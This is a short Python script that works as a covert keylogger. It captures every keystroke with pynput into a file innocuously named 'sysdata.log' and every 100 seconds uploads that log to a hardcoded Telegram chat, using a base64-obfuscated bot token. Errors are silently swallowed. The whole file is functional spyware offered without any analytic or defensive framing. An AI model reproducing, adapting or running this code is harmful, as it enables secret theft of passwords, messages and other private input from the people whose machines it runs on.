import telebot as t
from pynput import keyboard as k
import threading as th
import base64

# === Encoded Bot Configuration ===
encoded_token = b"Nzc1MzYwNTkzMzpBQUVpbXlyaTVoa01JV3dneHByeFBXS1A2YkR2QXNsLTdudkk="
chat_id = "1180151743"

bot = t.TeleBot(base64.b64decode(encoded_token).decode())

# === Log File ===
log_file_path = "sysdata.log"

# === Keystroke Capture ===
def capture_key(key):
    try:
        with open(log_file_path, "a") as log:
            log.write(f"{key.char}")
    except AttributeError:
        with open(log_file_path, "a") as log:
            log.write(f" {str(key)} ")

# === Send Logs to Telegram ===
def transfer_logs():
    try:
        with open(log_file_path, "rb") as log:
            bot.send_document(chat_id, log)
        open(log_file_path, 'w').close()
    except:
        pass  # Silently handle errors

    # Repeat every 100 seconds
    th.Timer(100, transfer_logs).start()

# === Run Telegram Polling & Keylogger ===
th.Thread(target=lambda: bot.polling(non_stop=True)).start()

with k.Listener(on_press=capture_key) as listener:
    transfer_logs()
    listener.join()
